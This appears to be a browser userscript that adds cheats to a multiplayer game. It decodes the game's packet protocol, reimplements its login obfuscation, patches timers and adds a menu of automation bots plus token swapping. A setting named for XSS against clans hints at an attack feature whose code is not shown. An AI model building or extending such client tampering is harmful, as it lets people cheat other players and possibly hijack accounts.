// === AUTO-GENERATED SAFETY PATCH ===
// Prevent undefined array crashes (e.g., eJ.length errors)
if (typeof eJ === "undefined") eJ = [];
if (typeof jJ === "undefined") jJ = [];
if (typeof FJ === "undefined") FJ = [];
if (typeof RJ === "undefined") RJ = [];
if (typeof lJ === "undefined") lJ = [];
if (typeof qY === "undefined") qY = [];
if (typeof wJ === "undefined") wJ = [];
if (typeof _ === "undefined") _ = [];
window.addEventListener("error", function (ev) {
    let msg = String(ev && ev.message || "");
    if (msg.indexOf("reading 'length'") !== -1 || msg.indexOf("reading \"length\"") !== -1) {
        console.error("[length-debug]", (ev && ev.filename ? ev.filename : "unknown") + ":" + (ev && ev.lineno ? ev.lineno : 0) + ":" + (ev && ev.colno ? ev.colno : 0));
        if (ev && ev.error && ev.error.stack) console.error(ev.error.stack);
    }
});
// === END SAFETY PATCH ===


var PQ = 337;
var z = {
    kicked: 0,
    joinedGame: 1,
    update: 2,
    loggedIn: 3,
    joinedClan: 4,
    clanJoinRejected: 5,
    leftClan: 6,
    cantPerformAction: 7,
    addClanPlayer: 8,
    removeClanPlayer: 9,
    addClan: 10,
    updateClan: 11,
    removeClan: 12,
    fullClanList: 13,
    clanJoinReq: 14,
    clanReqRejected: 15,
    skinOwned: 16,
    gotGift: 17,
    accountData: 18,
    usernameClaimed: 19,
    usernameTaken: 20,
    glbData: 21,
    challenge: 22,
    accountNotFound: 23,
    tryAgainLater: 24,
    showEditDisplay: 25,
    hideEditDisplay: 26,
    showStorage: 27,
    hideStorage: 28,
    matRewardAck: 29,
    matRewardDelivered: 30,
    joinGame: 0,
    iKeyState: 1,
    iAngle: 2,
    iChangeItem: 3,
    iChat: 4,
    login: 5,
    iClanJoinReq: 6,
    iClanCreate: 7,
    iClanLeave: 9,
    iClanJoinReqVerdict: 10,
    iClanKick: 11,
    iBuySkin: 12,
    iChangeSkin: 13,
    iGift: 14,
    iClaimUsername: 15,
    iGlbReq: 16,
    iAccountDataReq: 17,
    iPing: 18,
    iDisplayEdit: 19,
    iDeposit: 20,
    iWithdraw: 21,
    iReqMats: 22
}, v0 = {invalidProtocol: 0, afk: 1, tooManyConnections: 2, outdatedVersion: 3, connectionIdle: 4, loginFailed: 5};
var V = {
        player: 0,
        food: 1,
        stone: 2,
        wood: 3,
        windmill: 4,
        spike: 5,
        platform: 6,
        trap: 7,
        boostPad: 8,
        cannon: 9,
        bullet: 10,
        goldStone: 11,
        npcCow: 12,
        wall: 13,
        npcDuck: 14,
        wall1: 15,
        wall2: 16,
        spike1: 17,
        spike2: 18,
        windmill1: 19,
        windmill2: 20,
        boostPad1: 21,
        teleporter: 22,
        cannon1: 23,
        cannon2: 24,
        npcPig: 25,
        blocker: 26,
        tnt: 27,
        nuke: 28,
        landmine: 29,
        npcBear: 30,
        hole: 31,
        display: 32
    },
    u0 = [V.platform, V.landmine, V.trap, V.boostPad, V.boostPad1, V.teleporter, V.display, V.spike, V.spike1, V.spike2, V.wall, V.wall1, V.wall2, V.cannon, V.cannon1, V.cannon2, V.blocker, V.tnt, V.nuke, V.player, V.bullet, V.stone, V.goldStone, V.food, V.windmill, V.windmill1, V.windmill2, V.wood],
    RJ = [{name: "Cow", cost: 0, desc: "Nothing special here, just a cow hat.", special: !1}, {
        name: "Duck",
        cost: 0,
        desc: "Quack!",
        special: !1
    }, {name: "Piggy", cost: 0, desc: "A slaughted pig's head makes a good comestic.", special: !1}, {
        name: "Bear",
        cost: 0,
        desc: "Cute teddy bear hat.",
        special: !1
    }, {name: "Pixel", cost: 2000, desc: "Your player becomes pixelated.", special: !1}, {
        name: "Bush",
        cost: 1e4,
        desc: "Be a deadly cactus in the desert. Others can hit you to gain food. Gain food over time.",
        special: !0,
        inv: !0,
        rewards: !0
    }, {
        name: "Tree",
        cost: 1e4,
        desc: "Gives you wood over time. Others can hit you to gain wood.",
        inv: !0,
        special: !0,
        rewards: !0
    }, {
        name: "Stone",
        cost: 1e4,
        desc: "Gives you stone over time. Others can hit you to gain stone.",
        inv: !0,
        special: !0,
        rewards: !0
    }, {name: "EMP", cost: 20000, desc: "Cannons don't shoot you.", special: !0}, {
        name: "Tube",
        cost: 7000,
        desc: "Allows you to swim around in water.",
        special: !0
    }, {name: "Tail", cost: 15000, desc: "You move faster.", dmgFactor: 1, moveFactor: 1.4, special: !0}, {
        name: "Mole",
        cost: 20000,
        desc: "Press F to go underground. You can move through objects while you are underground.",
        special: !0,
        canUse: !0
    }, {
        name: "Eye",
        cost: 20000,
        desc: "Increases your view range by 20% and lets you see enemy traps.",
        viewScale: 2,
        special: !0
    }, {name: "Medic", cost: 7000, desc: "Regenerates 5 HP per second.", special: !0}];
for (let J = 0; J < RJ.length; J++) {
    let Q = RJ[J];
    Q.id = J, Q.dmgFactor = Q.dmgFactor || 1, Q.moveFactor = Q.moveFactor || 1
}
var $J = [{
    name: "Axe",
    isWeapon: !0,
    damage: 0.25,
    blockDamage: 0.25,
    range: 1,
    reload: 400,
    woodReward: 4,
    foodReward: 2,
    stoneReward: 2,
    goldReward: 5,
    moveSpeed: 1,
    uiY: 10,
    uiX: -5,
    uiScale: 1,
    digSize: 1,
    desc: "A tool best for gathering resources.",
    subItems: ["Diamond Axe", "Gold Axe", "Diamond Hammer", "Gold Hammer", "Hammer"]
}, {
    name: "Sword",
    isWeapon: !0,
    damage: 30,
    blockDamage: 30,
    range: 1.4,
    reload: 500,
    woodReward: 1,
    foodReward: 1,
    stoneReward: 1,
    goldReward: 1,
    moveSpeed: 0.85,
    uiY: 12,
    uiX: -7,
    uiScale: 0.8,
    digSize: 1,
    desc: "Increased range and damage but slower cooldown. Best for close combat.",
    subItems: ["Diamond Sword", "Gold Sword"]
}, {
    name: "Bat",
    isWeapon: !0,
    damage: 0.2,
    blockDamage: 0.2,
    range: 1.4,
    reload: 400,
    woodReward: 1,
    foodReward: 1,
    stoneReward: 1,
    goldReward: 1,
    repelFactor: 3,
    moveSpeed: 1,
    uiY: 14,
    uiX: -12,
    uiScale: 0.9,
    digSize: 1,
    desc: "High knockbacks with increased range.",
    canEditDisplay: !0,
    subItems: ["Diamond Bat", "Gold Bat"]
}, {
    name: "Musket",
    isWeapon: !0,
    range: 1.8,
    isProj: !0,
    animFactor: 3,
    woodReward: 1,
    foodReward: 1,
    stoneReward: 1,
    goldReward: 1,
    proj: V.bullet,
    projRecoil: 30,
    projR: 136,
    projDamage: 0.5,
    projSpeed: 100,
    projIter: 5,
    projSize: 7,
    damage: 0.2,
    blockDamage: 0.2,
    stoneCost: 10,
    reload: 1500,
    uiY: 16,
    uiX: -15,
    uiAngle: -Math.PI / 4,
    uiScale: 0.88,
    moveSpeed: 0.65,
    digSize: 1,
    desc: "Ranged weapon with insane damage. A little heavy to carry.",
    subItems: ["Diamond Musket", "Gold Musket"]
}, {
    name: "Apple",
    isFood: !0,
    hpRegen: 0.25,
    reload: 400,
    foodCost: 5,
    uiY: 10,
    uiScale: 1.2,
    desc: "Heals 25 HP when consumed.",
    subItems: ["Golden Apple", "Cookie"]
}, {
    name: "Spike",
    placeBlock: V.spike,
    canBlockHurt: !0,
    touchDmg: 0.2,
    size: 35,
    reload: 200,
    woodCost: 20,
    stoneCost: 5,
    blockHealth: 4,
    desc: "Hurts enemies that touch it.",
    subItems: ["Stinger", "Toxic"]
}, {
    name: "Trap",
    placeBlock: V.trap,
    size: 40,
    canBeWalkedOver: !0,
    isTrap: !0,
    reload: 200,
    woodCost: 30,
    stoneCost: 30,
    blockHealth: 2.5,
    desc: "A hole in the ground that traps enemies that walk into it.",
    subItems: ["Big Trap"]
}, {
    name: "Windmill",
    placeBlock: V.windmill,
    goldGen: 1,
    size: 35,
    reload: 200,
    woodCost: 50,
    stoneCost: 10,
    desc: "Generates 1 gold per second.",
    blockHealth: 4,
    blockProj: !0,
    subItems: ["Generator", "Turbine"]
}, {
    name: "Booster",
    placeBlock: V.boostPad,
    size: 35,
    reload: 200,
    woodCost: 5,
    stoneCost: 20,
    canBeWalkedOver: !0,
    boostAmount: 80,
    blockHealth: 1.5,
    desc: "A pad that boosts everything that walks on it in the direction of the arrow.",
    subItems: ["Display", "Teleporter", "Thruster"]
}, {
    name: "Cannon",
    placeBlock: V.cannon,
    size: 33,
    isCannon: !0,
    bulletSize: 18,
    bulletSpeed: 50,
    bulletDmg: 0.15,
    bulletRepel: 30,
    cannonReload: 30,
    reload: 200,
    woodCost: 200,
    stoneCost: 150,
    blockHealth: 4,
    desc: "Auto shoots at nearby enemies.",
    subItems: ["Sniper", "Gunner"]
}, {
    name: "Platform",
    placeBlock: V.platform,
    size: 40,
    reload: 200,
    woodCost: 20,
    onlyInWater: !0,
    canBeWalkedOver: !0,
    canBePlacedOver: !0,
    blockHealth: 3,
    desc: "Can be used to make bridges in water.",
    subItems: ["Nuke", "Bomb", "Landmine", "Blocker"]
}, {
    name: "Wall",
    placeBlock: V.wall,
    size: 42,
    reload: 200,
    woodCost: 0,
    stoneCost: 50,
    desc: "A strong block.",
    blockHealth: 6,
    blockProj: !0,
    subItems: ["Boulder", "Rock"]
}, {
    name: "Rock",
    placeBlock: V.wall1,
    size: 44,
    reload: 200,
    woodCost: 0,
    stoneCost: 100,
    goldCost: 400,
    desc: "A stronger block.",
    blockHealth: 9,
    blockProj: !0,
    showInSlot: !1
}, {
    name: "Boulder",
    placeBlock: V.wall2,
    size: 46,
    reload: 200,
    woodCost: 0,
    stoneCost: 200,
    goldCost: 800,
    desc: "The strongest wall along with mole resistance to your ass!.",
    moleProof: !0,
    blockHealth: 12,
    blockProj: !0,
    showInSlot: !1
}, {
    name: "Toxic",
    placeBlock: V.spike1,
    canBlockHurt: !0,
    touchDmg: 0.3,
    size: 35,
    reload: 200,
    foodCost: 10,
    woodCost: 40,
    stoneCost: 20,
    goldCost: 0,
    blockHealth: 6,
    desc: "Hurts & poisons enemies that touch it for 5 second.",
    canPoison: !0,
    showInSlot: !1
}, {
    name: "Stinger",
    placeBlock: V.spike2,
    canBlockHurt: !0,
    touchDmg: 0.4,
    size: 40,
    reload: 200,
    woodCost: 100,
    stoneCost: 50,
    goldCost: 600,
    blockHealth: 7,
    desc: "Mole resistant spike that hurts enemies that touch it.",
    moleProof: !0,
    showInSlot: !1
}, {
    name: "Thruster",
    placeBlock: V.boostPad1,
    size: 35,
    reload: 200,
    woodCost: 15,
    stoneCost: 40,
    goldCost: 150,
    canBeWalkedOver: !0,
    boostAmount: 120,
    blockHealth: 2,
    desc: "A faster version of booster.",
    showInSlot: !1
}, {
    name: "Turbine",
    placeBlock: V.windmill1,
    goldGen: 5,
    size: 35,
    reload: 200,
    woodCost: 200,
    stoneCost: 50,
    goldCost: 750,
    desc: "Generates 5 gold per second.",
    blockHealth: 6,
    blockProj: !0,
    showInSlot: !1
}, {
    name: "Generator",
    placeBlock: V.windmill2,
    goldGen: 10,
    size: 35,
    reload: 200,
    woodCost: 400,
    stoneCost: 100,
    goldCost: 1500,
    desc: "Generates 10 gold per second.",
    blockHealth: 8,
    blockProj: !0,
    showInSlot: !1
}, {
    name: "Cookie",
    isFood: !0,
    hpRegen: 0.35,
    reload: 400,
    foodCost: 15,
    goldCost: 50,
    uiY: 6,
    uiScale: 1.35,
    desc: "Heals 35 HP when consumed.",
    showInSlot: !1
}, {
    name: "Teleporter",
    placeBlock: V.teleporter,
    size: 35,
    reload: 200,
    woodCost: 60,
    stoneCost: 60,
    goldCost: 500,
    canBeWalkedOver: !0,
    blockHealth: 1.5,
    desc: "Teleports entities to a random location when they walk over it",
    showInSlot: !1
}, {
    name: "Gunner",
    placeBlock: V.cannon1,
    size: 33,
    isCannon: !0,
    bulletSize: 18,
    bulletSpeed: 35,
    bulletDmg: 0.05,
    bulletRepel: 12,
    cannonReload: 7,
    reload: 200,
    woodCost: 400,
    stoneCost: 300,
    goldCost: 500,
    blockHealth: 5,
    desc: "Fast reload but low bullet damage and speed.",
    showInSlot: !1
}, {
    name: "Sniper",
    placeBlock: V.cannon2,
    size: 33,
    isCannon: !0,
    bulletSize: 12,
    bulletSpeed: 100,
    cannonReload: 60,
    bulletDmg: 0.4,
    bulletRepel: 50,
    reload: 200,
    woodCost: 800,
    stoneCost: 600,
    goldCost: 1000,
    blockHealth: 5,
    cannonRange: 600,
    desc: "Long range, faster bullets, more damage, but slow reload.",
    showInSlot: !1
}, {
    name: "Big Trap",
    placeBlock: V.trap,
    size: 70,
    canBeWalkedOver: !0,
    isTrap: !0,
    reload: 200,
    woodCost: 100,
    stoneCost: 100,
    blockHealth: 5,
    goldCost: 500,
    desc: "A bigger hole in the ground that traps enemies that walk into it.",
    showInSlot: !1
}, {
    name: "Hammer",
    isWeapon: !0,
    damage: 0.1,
    blockDamage: 0.65,
    range: 1,
    animFactor: 1.2,
    reload: 450,
    woodReward: 1,
    foodReward: 1,
    stoneReward: 4,
    goldReward: 10,
    moveSpeed: 0.9,
    uiY: 10,
    uiX: -5,
    uiScale: 1,
    desc: "Deals heavy damage to blocks but low damage to mobs. Gives 4x stone and 5x gold.",
    showInSlot: !1
}, {
    name: "Golden Apple",
    isFood: !0,
    hpRegen: 0.3,
    healOverTime: !0,
    attractMobs: !0,
    reload: 400,
    foodCost: 25,
    goldCost: 500,
    uiY: 10,
    uiScale: 1.2,
    desc: "Heals 30 HP when consumed and then heals 10 HP every second for 5 seconds. Attracts mobs towards you.",
    showInSlot: !1
}, {
    name: "Blocker",
    placeBlock: V.blocker,
    size: 35,
    reload: 200,
    woodCost: 40,
    stoneCost: 20,
    goldCost: 250,
    desc: "Prevents players from placing blocks nearby. Blocks impact of explosion.",
    blockHealth: 4,
    showInSlot: !1
}, {
    name: "Landmine",
    placeBlock: V.landmine,
    size: 34,
    reload: 200,
    woodCost: 60,
    stoneCost: 60,
    goldCost: 250,
    desc: "Cuases a small explosion when someone walks over it.",
    blockHealth: 3,
    isExplosive: !0,
    explodeRange: 100,
    explodeBlockDmg: 2,
    explodePlayerDmg: 0.3,
    explodeRepel: 30,
    canBeWalkedOver: !0,
    showInSlot: !1
}, {
    name: "Bomb",
    placeBlock: V.tnt,
    size: 40,
    reload: 200,
    woodCost: 200,
    stoneCost: 200,
    goldCost: 500,
    desc: "Explodes when hit by a bullet. 400 damage to blocks and 40 damage to players.",
    blockHealth: 4,
    digSize: 150,
    isExplosive: !0,
    explodeRange: 300,
    explodeBlockDmg: 4,
    explodePlayerDmg: 0.4,
    explodeRepel: 50,
    showInSlot: !1
}, {
    name: "Nuke",
    placeBlock: V.nuke,
    size: 43,
    reload: 200,
    woodCost: 500,
    stoneCost: 500,
    goldCost: 5000,
    desc: "Giant explosion when it gets hit by a bullet. 700 damage to blocks and 50 damage to players",
    blockHealth: 6,
    digSize: 255,
    isExplosive: !0,
    explodeRange: 400,
    explodeBlockDmg: 7,
    explodePlayerDmg: 0.5,
    explodeRepel: 80,
    showInSlot: !1
}, {
    name: "Gold Sword",
    isWeapon: !0,
    damage: 0.38,
    blockDamage: 0.38,
    range: 1.4,
    reload: 500,
    woodReward: 2,
    foodReward: 2,
    stoneReward: 2,
    goldReward: 2,
    goldCost: 150,
    moveSpeed: 0.85,
    uiY: 12,
    uiX: -7,
    uiScale: 0.8,
    desc: "Better variant of Sword.",
    digSize: 1.25,
    showInSlot: !1
}, {
    name: "Diamond Sword",
    isWeapon: !0,
    damage: 0.42,
    blockDamage: 0.42,
    range: 1.4,
    reload: 500,
    woodReward: 3,
    foodReward: 3,
    stoneReward: 3,
    goldReward: 3,
    goldCost: 300,
    moveSpeed: 0.85,
    uiY: 12,
    uiX: -7,
    uiScale: 0.8,
    digSize: 1.5,
    desc: "Best variant of Sword.",
    showInSlot: !1
}, {
    name: "Gold Axe",
    isWeapon: !0,
    damage: 0.28,
    blockDamage: 0.28,
    range: 1,
    reload: 400,
    woodReward: 8,
    foodReward: 4,
    stoneReward: 4,
    goldReward: 10,
    moveSpeed: 1,
    goldCost: 125,
    uiY: 10,
    uiX: -5,
    uiScale: 1,
    digSize: 1.25,
    desc: "Better variant of Axe.",
    showInSlot: !1
}, {
    name: "Diamond Axe",
    isWeapon: !0,
    damage: 0.3,
    blockDamage: 0.3,
    range: 1,
    reload: 400,
    woodReward: 12,
    foodReward: 6,
    stoneReward: 6,
    goldReward: 15,
    moveSpeed: 1,
    goldCost: 250,
    uiY: 10,
    uiX: -5,
    uiScale: 1,
    digSize: 1.5,
    desc: "Best variant of Axe.",
    showInSlot: !1
}, {
    name: "Gold Hammer",
    isWeapon: !0,
    damage: 0.15,
    blockDamage: 0.72,
    range: 1,
    animFactor: 1.2,
    reload: 450,
    woodReward: 1,
    foodReward: 1,
    stoneReward: 8,
    goldReward: 20,
    moveSpeed: 0.9,
    goldCost: 125,
    uiY: 10,
    uiX: -5,
    uiScale: 1,
    digSize: 1.25,
    desc: "Better variant of Hammer",
    showInSlot: !1
}, {
    name: "Diamond Hammer",
    isWeapon: !0,
    damage: 0.2,
    blockDamage: 0.8,
    range: 1,
    animFactor: 1.2,
    reload: 450,
    woodReward: 1,
    foodReward: 1,
    stoneReward: 12,
    goldReward: 30,
    goldCost: 250,
    moveSpeed: 0.9,
    uiY: 10,
    uiX: -5,
    uiScale: 1,
    digSize: 1.5,
    desc: "Best variant of Hammer.",
    showInSlot: !1
}, {
    name: "Gold Bat",
    isWeapon: !0,
    damage: 0.25,
    blockDamage: 0.25,
    range: 1.4,
    reload: 400,
    woodReward: 2,
    foodReward: 2,
    stoneReward: 2,
    goldReward: 2,
    goldCost: 125,
    repelFactor: 3,
    moveSpeed: 1,
    uiY: 14,
    uiX: -12,
    uiScale: 0.9,
    digSize: 1.25,
    canEditDisplay: !0,
    desc: "Better variant of Bat.",
    showInSlot: !1
}, {
    name: "Diamond Bat",
    isWeapon: !0,
    damage: 0.3,
    blockDamage: 0.3,
    range: 1.4,
    reload: 400,
    woodReward: 3,
    foodReward: 3,
    stoneReward: 3,
    goldReward: 3,
    goldCost: 250,
    repelFactor: 3,
    moveSpeed: 1,
    uiY: 14,
    uiX: -12,
    uiScale: 0.9,
    digSize: 1.5,
    desc: "Best variant of Bat.",
    canEditDisplay: !0,
    showInSlot: !1
}, {
    name: "Gold Musket",
    isWeapon: !0,
    range: 1.8,
    isProj: !0,
    animFactor: 3,
    woodReward: 2,
    foodReward: 2,
    stoneReward: 2,
    goldReward: 2,
    proj: V.bullet,
    projRecoil: 30,
    projR: 136,
    projDamage: 0.6,
    projSpeed: 100,
    projIter: 5,
    projSize: 7,
    damage: 0.2,
    blockDamage: 0.2,
    stoneCost: 10,
    goldCost: 250,
    reload: 1500,
    uiY: 16,
    uiX: -15,
    uiAngle: -Math.PI / 4,
    uiScale: 0.88,
    moveSpeed: 0.7,
    digSize: 1.25,
    desc: "Better variant of Musket. Lighter to carry and more damage.",
    showInSlot: !1
}, {
    name: "Diamond Musket",
    isWeapon: !0,
    range: 1.8,
    isProj: !0,
    animFactor: 3,
    woodReward: 3,
    foodReward: 3,
    stoneReward: 3,
    goldReward: 3,
    proj: V.bullet,
    projRecoil: 30,
    projR: 136,
    projDamage: 0.65,
    projSpeed: 100,
    projIter: 5,
    projSize: 7,
    damage: 0.2,
    blockDamage: 0.2,
    stoneCost: 10,
    goldCost: 500,
    reload: 1500,
    uiY: 16,
    uiX: -15,
    uiAngle: -Math.PI / 4,
    uiScale: 0.88,
    moveSpeed: 0.75,
    digSize: 1.5,
    desc: "Best variant of Musket. Lightest to carry and deals the most damage.",
    showInSlot: !1
}, {
    name: "Display",
    placeBlock: V.display,
    size: 40,
    reload: 200,
    woodCost: 50,
    stoneCost: 50,
    goldCost: 50,
    desc: "A LED display on which you can write text. Hit with bat to edit later on.",
    blockHealth: 3,
    canBeWalkedOver: !0,
    showInSlot: !1
}], y0 = {};
for (let J = 0; J < $J.length; J++) {
    let Q = $J[J];
    Q.id = J, Q.reload && (Q.repelFactor = Q.repelFactor || 1, Q.blockDamage = Q.blockDamage || Q.damage), Q.foodCost = Q.foodCost || 0, Q.goldCost = Q.goldCost || 0, Q.woodCost = Q.woodCost || 0, Q.stoneCost = Q.stoneCost || 0, Q.goldCost = Q.goldCost || 0, Q.blockHealth = 1 / Q.blockHealth, Q.range = Q.range || 1, Q.moveSpeed = Q.moveSpeed || 1, y0[Q.name] = Q
}
for (let J = 0; J < $J.length; J++) {
    let Q = $J[J];
    if (Q.subItems) for (let Y = 0; Y < Q.subItems.length; Y++) {
        let $ = Q.subItems[Y];
        Q.subItems[Y] = y0[$]
    }
}
var xJ = ["#d9aa6f", "#dbc7b1", "#8da1e4", "#fba9ae", "#faabff", "#a3e089"];
var xQ = 2 * Math.PI;

function dQ(J) {
    return J / 255 * xQ
}

function p0(J) {
    if (J %= xQ, J < 0) J += xQ;
    return Math.round(J / xQ * 255)
}

class XY {
    view;
    offset;

    constructor(J, Q = 0) {
        if (J instanceof Uint8Array) this.view = new DataView(J.buffer, J.byteOffset, J.byteLength); else this.view = new DataView(J);
        this.offset = Q
    }

    readUint8() {
        return this.view.getUint8(this.offset++)
    }

    readUint16() {
        let J = this.view.getUint16(this.offset);
        return this.offset += 2, J
    }

    readUint32() {
        let J = this.view.getUint32(this.offset);
        return this.offset += 4, J
    }

    readBigUint64() {
        let J = this.view.getBigUint64(this.offset);
        return this.offset += 8, J
    }

    readFloat32() {
        let J = this.view.getFloat32(this.offset);
        return this.offset += 4, J
    }

    readString() {
        let J = this.readUint8(), Q = new Uint8Array(this.view.buffer, this.view.byteOffset + this.offset, J);
        return this.offset += J, new TextDecoder().decode(Q)
    }

    skip(J) {
        this.offset += J
    }

    remaining() {
        return this.view.byteLength - this.offset
    }
}

function x0(J) {
    if (typeof J !== "string") J = J == null ? "" : String(J);
    if (J.length === 0) J = "0";
    let Q = J.length, Y = new Uint8Array(3 + Q), $ = new DataView(Y.buffer);
    $.setUint8(0, z.login), $.setUint16(1, PQ);
    let H = PQ % 255;
    for (let G = 0; G < Q; G++) Y[3 + G] = J.charCodeAt(Q - G - 1) ^ H;
    let F = Y[3 + PQ % Q];
    return {buffer: Y, key: F}
}

function d0(J, Q) {
    let Y = new Uint8Array(J);
    for (let F = 0; F < Y.length; F++) Y[F] ^= Q;
    let $ = PQ % Y.length, H = Y[0];
    return Y[0] = Y[$], Y[$] = H, Y
}

function m0(J, Q) {
    let Y = 0, $ = [];
    if (Q.f !== void 0 && Q.f > 0) Y |= 1, $.push(Q.f);
    if (Q.w !== void 0 && Q.w > 0) Y |= 2, $.push(Q.w);
    if (Q.s !== void 0 && Q.s > 0) Y |= 4, $.push(Q.s);
    if (Q.g !== void 0 && Q.g > 0) Y |= 8, $.push(Q.g);
    let H = new Uint8Array(3 + $.length * 4), F = new DataView(H.buffer);
    F.setUint8(0, z.iGift), F.setUint8(1, J), F.setUint8(2, Y);
    for (let G = 0; G < $.length; G++) F.setUint32(3 + G * 4, $[G]);
    return H
}

function IY(J, Q, Y, $, H) {
    let F = new Uint8Array(17), G = new DataView(F.buffer);
    return G.setUint8(0, J), G.setUint32(1, Q), G.setUint32(5, Y), G.setUint32(9, $), G.setUint32(13, H), F
}

function o0(J, Q = 0, Y = 0, $ = 0) {
    return new Uint8Array([z.iKeyState, J | Q | Y | $])
}
if (document.readyState === "loading") await new Promise((J) => document.addEventListener("DOMContentLoaded", J, {once: !0}));
console.log("loaded");
var D6 = new Blob([`self.onmessage = (e) => { 
    const { type, delay, id } = e.data;
    if (type === 'start') setTimeout(() => self.postMessage({ id }), delay);
    if (type === 'interval') setInterval(() => self.postMessage({ id }), delay);
  };`], {type: "text/javascript"}), B0 = new Worker(URL.createObjectURL(D6)), N0 = new Map;
B0.onmessage = (J) => {
    let Q = N0.get(J.data.id);
    if (Q) Q()
};
window.setTimeout = (J, Q) => {
    let Y = Math.random();
    return N0.set(Y, J), B0.postMessage({type: "start", delay: Q, id: Y}), Y
};
window.setInterval = (J, Q) => {
    let Y = Math.random();
    return N0.set(Y, J), B0.postMessage({type: "interval", delay: Q, id: Y}), Y
};
var G0 = document.createElement("script");
G0.src = "https://unpkg.com/guify@0.12.0/lib/guify.min.js";
document.head.appendChild(G0);
await new Promise((J) => G0.onload = () => J(void 0));
var ZJ = JSON.parse(localStorage.poopooOptions || "{}"), S = {
    showKillFeed: ZJ.showKillFeed ?? !0,
    hideGiftMessages: ZJ.hideGiftMessages ?? !1,
    autoSend: ZJ.autoSend ?? !1,
    autoSendTargetIdx: ZJ.autoSendTargetIdx ?? 0,
    autoHeal: ZJ.autoHeal ?? !1,
    botControl: ZJ.botControl ?? !1,
    pvpBot: ZJ.pvpBot ?? !1,
    bodyguardBot: ZJ.bodyguardBot ?? !1,
    bountyBot: ZJ.bountyBot ?? !1,
    trainBot: ZJ.trainBot ?? !1,
    screenVision: ZJ.screenVision ?? !0,
    autoRespawn: ZJ.autoRespawn ?? !1,
    autoAccept: ZJ.autoAccept ?? !0,
    zoom: parseFloat(localStorage.ZOOM) || ZJ.zoom || 1.5,
    token: localStorage.playerId || ZJ.token || crypto.randomUUID(),
    clownMode: ZJ.clownMode ?? !1
};
if (!localStorage.playerId) localStorage.playerId = S.token;

function HJ() {
    localStorage.poopooOptions = JSON.stringify({
        showKillFeed: S.showKillFeed,
        hideGiftMessages: S.hideGiftMessages,
        autoSend: S.autoSend,
        autoSendTargetIdx: S.autoSendTargetIdx,
        autoHeal: S.autoHeal,
        botControl: S.botControl,
        pvpBot: S.pvpBot,
        bodyguardBot: S.bodyguardBot,
        bountyBot: S.bountyBot,
        trainBot: S.trainBot,
        screenVision: S.screenVision,
        autoRespawn: S.autoRespawn,
        autoAccept: S.autoAccept,
        zoom: S.zoom,
        token: S.token,
        clownMode: S.clownMode
    }), localStorage.playerId = S.token
}

var hQ = new guify({
    title: "d+Tokenholder",
    theme: {
        name: "LOUX",
        colors: {
            panelBackground: "rgb(0,0,0)",
            componentBackground: "rgb(34, 3, 3)",
            componentForeground: "rgb(120, 0, 0)",
            textPrimary: "rgb(255, 0, 0)",
            textSecondary: "rgb(255,255,255)",
            textHover: "rgb(255, 16, 43)"
        },
        font: {fontSize: "20px", fontWeight: "0.5"}
    },
    align: "right",
    width: 550,
    barMode: "none",
    panelMode: "none",
    opacity: 0.8,
    root: window.container,
    open: !1
});
hQ.Register({type: "folder", label: "Token", open: !1});
var C6 = [{
    type: "checkbox", label: "Show Kill Feed", object: S, property: "showKillFeed", onChange: (J) => {
        U0 = J, HJ()
    }
}, {
    type: "checkbox", label: "Hide Gift Messages", object: S, property: "hideGiftMessages", onChange: () => {
        HJ()
    }
}, {
    type: "checkbox", label: "Auto Send", object: S, property: "autoSend", onChange: (J) => {
        if (c0 = J, c0) g5(); else _6();
        HJ()
    }
}, {
    type: "checkbox", label: "Auto Heal", object: S, property: "autoHeal", onChange: (J) => {
        d8 = J;
        if (d8) L8(); else N8();
        HJ()
    }
}, {
    type: "checkbox", label: "Bot Control", object: S, property: "botControl", onChange: (J) => {
        botControlEnabled = J;
        if (botControlEnabled) startBotControl(); else stopBotControl();
        HJ()
    }
}, {
    type: "checkbox", label: "PVP Bot", object: S, property: "pvpBot", onChange: (J) => {
        pvpBotEnabled = J, HJ()
    }
}, {
    type: "checkbox", label: "Bodyguard Bot", object: S, property: "bodyguardBot", onChange: (J) => {
        bodyguardBotEnabled = J, HJ()
    }
}, {
    type: "checkbox", label: "Bounty Bot", object: S, property: "bountyBot", onChange: (J) => {
        bountyBotEnabled = J;
        if (!bountyBotEnabled) botBountyClearContract(!0);
        HJ()
    }
}, {
    type: "checkbox", label: "Train Bot", object: S, property: "trainBot", onChange: (J) => {
        trainBotEnabled = J;
        if (!trainBotEnabled) botResetTrainTarget();
        HJ()
    }
}, {
    type: "checkbox", label: "Screen Vision", object: S, property: "screenVision", onChange: (J) => {
        botScreenVisionEnabled = J;
        if (!J) botResetScreenVision();
        HJ()
    }
}, {
    type: "checkbox", label: "Auto Respawn", object: S, property: "autoRespawn", onChange: (J) => {
        mJ = J, HJ()
    }
}, {
    type: "checkbox", label: "Auto Accept", object: S, property: "autoAccept", onChange: () => {
        HJ()
    }
}, {
    type: "range", label: "Zoom", min: 1, max: 3, step: 0.05, object: S, property: "zoom", onChange: (J) => {
        localStorage.ZOOM = J, HJ()
    }
}, {
    type: "range",
    label: "Auto Send Index",
    min: 0,
    max: 10,
    step: 1,
    object: S,
    property: "autoSendTargetIdx",
    onChange: () => {
        HJ()
    }
}, {
    type: "checkbox", label: "Clown Mode", object: S, property: "clownMode", onChange: () => {
        if (S.clownMode) D0(); else v5();
        HJ()
    }
}];
hQ.Register([{
    type: "text", label: "Token", object: S, property: "token", onChange: (J) => {
        localStorage.playerId = J, HJ()
    }
}, {
    type: "button", label: "Copy Token", action: () => {
        navigator.clipboard.writeText(S.token).then(() => {
            O("Token copied to clipboard!")
        }).catch(() => {
            O("Failed to copy token")
        })
    }
}, {
    type: "button", label: "Set Token", action: () => {
        let J = window.prompt(`Enter new token below.
WARNING: Make sure to copy your current token before proceeding.`);
        if (J) {
            if (!R5(J)) {
                O("Invalid token format.");
                return
            }
            S.token = J, localStorage.playerId = J, HJ(), O("Token updated! Refresh to apply.")
        }
    }
}], {folder: "Token"});
hQ.Register(C6);
var xY = {clanIdx: ZJ.xssClanIdx ?? 0};

function O6() {
    localStorage.poopooOptions = JSON.stringify({
        ...JSON.parse(localStorage.poopooOptions || "{}"),
        xssClanIdx: xY.clanIdx
    })
}

var S6 = {
    eu2: "wss://eu2.poopoo.pro/",
    eu1: "wss://eu.poopoo.pro/",
    us1: "wss://us.poopoo.pro/",
    us2: "wss://us2.poopoo.pro/"
};

function X6() {
    if (!h || !h.url) return null;
    for (let [J, Q] of Object.entries(S6)) if (h.url.includes(J) || h.url.includes(Q.replace("wss://", "").replace("/", ""))) return Q;
    return null
}

